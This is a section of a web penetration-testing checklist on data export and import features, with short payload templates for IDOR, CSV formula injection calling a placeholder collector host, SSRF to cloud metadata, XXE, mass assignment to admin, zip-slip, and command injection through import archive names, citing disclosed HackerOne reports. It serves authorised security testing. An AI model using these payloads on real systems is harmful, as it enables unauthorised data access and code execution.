<!-- status: done -->
## WEB-FXN-19 · Export / import / data {#web-fxn-19}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-SRV-02](#web-srv-02) · **🔧 Payload bank** [→32](#web-hunt-32) · [→14](#web-hunt-14) · [→07](#web-hunt-07) · **Checks** 11 (5×P1, 4×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · data export, import, backup, reporting — comprehensive, step-by-step. Benign proof only (a harmless marker, an OOB ping). Tooling: Burp (Proxy/Repeater), your collector, a spreadsheet to open exports.

### Checks (priority order)

#### 🔴 **P1** Export another user's / org's data (IDOR)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** export takes a scope/user/org id.

1. Capture your own export request; in Repeater swap the user_id/org to a second account/org.
2. Request the export and confirm you receive data outside your scope.

~~~~text
PAYLOAD: POST /export {"user_id":<B>} · GET /report?org=<OTHER>
~~~~

**Confirm:** you export another scope's data.  
**Escalate:** mass data theft.

#### 🔴 **P1** CSV / formula injection in export
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** user input flows into an exported sheet.

1. Store a value starting with = + - @ in a field (name, note).
2. Trigger the export and open it in a spreadsheet; confirm the cell is a live formula (benign marker only).

~~~~text
PAYLOAD: name = =HYPERLINK("//YOUR-COLLECTOR","x") · =1+1
~~~~

**Confirm:** the exported cell holds a live formula.  
**Escalate:** client-side code on whoever opens it — do not weaponize.

#### 🔴 **P1** SSRF / XXE via import
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** import accepts a URL or an XML/doc file.

1. Point import-by-URL at your collector, then an internal host / cloud metadata.
2. Separately, upload an XML/OOXML file carrying a benign OOB XXE entity.

~~~~text
PAYLOAD: import_url=http://169.254.169.254/ · XML external-entity → OOB
~~~~

**Confirm:** the server fetches your URL / resolves your entity.  
**Escalate:** SSRF / XXE.

#### 🟠 **P2** Mass-assignment / overwrite via import
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** import maps rows to objects.

1. Add columns the UI never sends (role, owner_id, id, balance, verified); import.
2. Re-read to confirm injected fields, or overwrite of another user's row by id.

~~~~text
PAYLOAD: CSV columns email,role,owner_id → role=admin,owner_id=<B>
~~~~

**Confirm:** import sets privileged fields / overwrites foreign rows.  
**Escalate:** privesc / cross-user write.

#### 🟠 **P2** Export job IDOR / link leakage
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** exports produce a download job/link.

1. Enumerate export job ids; fetch another user's finished export.
2. Check whether the download link is unauthenticated or predictable.

~~~~text
PAYLOAD: GET /exports/{id}/download (no auth / adjacent id)
~~~~

**Confirm:** you download someone else's export.  
**Escalate:** data leak.

#### 🟡 **P3** Zip-slip / path traversal on import archive
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** import accepts an archive.

1. Upload a zip with ../ entries targeting a benign path to escape the extract dir.
2. Confirm a file lands outside.

~~~~text
PAYLOAD: zip with ../../app/benign entries
~~~~

**Confirm:** extraction escapes the target dir.  
**Escalate:** overwrite → RCE.

#### 🟠 **P2** Over-export (excessive fields)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** export returns object fields.

1. Inspect the export for fields the UI hides (password hashes, 2FA secrets, internal flags, other users' refs).
2. Confirm the excess data is present.

~~~~text
PAYLOAD: export → is password_hash / 2fa_secret / internal_notes present?
~~~~

**Confirm:** the export includes sensitive hidden fields.  
**Escalate:** data exposure.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly (a harmless marker, an OOB ping), then stop.

#### 🔴 **P1** RCE via project / bulk import · H1 #1609965 (GitLab, $33,510) · #1672388 (GitLab)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an import unpacks an archive and shells out (tar/validators) on attacker-controlled names.

1. Craft an import archive whose entry name/validator input injects a benign command (e.g. tee /tmp/<marker>).
2. Run the import.

**Confirm:** your benign marker file/callback appears. Stop — no further commands.  
**Impact:** import → RCE.

#### 🔴 **P1** Arbitrary file read / path traversal during import · H1 #1132378 (GitLab, $16,000)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the import resolves file paths/symlinks without containment.

1. Include a traversal/symlink entry pointing at a benign readable file.

**Confirm:** a file outside the import dir is read back (benign target).  
**Impact:** credential/secret disclosure.

#### 🟠 **P2** CSV / spreadsheet formula injection in exports · H1 #277525 (WordCamp Talks)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** user input is written to CSV/XLSX exports without sanitization.

1. Submit a field starting with a formula marker; export and open.

~~~~text
PAYLOAD: =1+1 then a benign =HYPERLINK(...) marker
~~~~

**Confirm:** the exported cell evaluates.  
**Impact:** formula injection → data/command risk on the opener's machine.
